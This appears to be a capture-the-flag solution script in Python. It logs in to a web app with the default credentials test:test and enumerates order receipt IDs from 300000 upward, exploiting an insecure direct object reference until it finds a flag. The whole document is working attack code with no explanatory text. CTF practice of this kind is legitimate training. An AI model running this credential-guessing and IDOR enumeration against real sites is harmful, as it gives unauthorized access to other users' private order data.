import sys, re, urllib.request, urllib.parse, http.cookiejar
base = sys.argv[1].rstrip('/')
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
def get(p, data=None):
    if data is not None: data = urllib.parse.urlencode(data).encode()
    return op.open(base + p, data).read().decode(errors='replace')
# default creds test:test (from HTML comment)
get('/', {'username': 'test'})
get('/password/test', {'password': 'test'})
# IDOR on receipt ids: fuzz around the user's order ids
for oid in range(300000, 300600):
    m = re.search(r'FLAG\{[^}]+\}', get('/order/%d/receipt' % oid))
    if m:
        print(m.group(0)); sys.exit(0)
sys.exit(1)
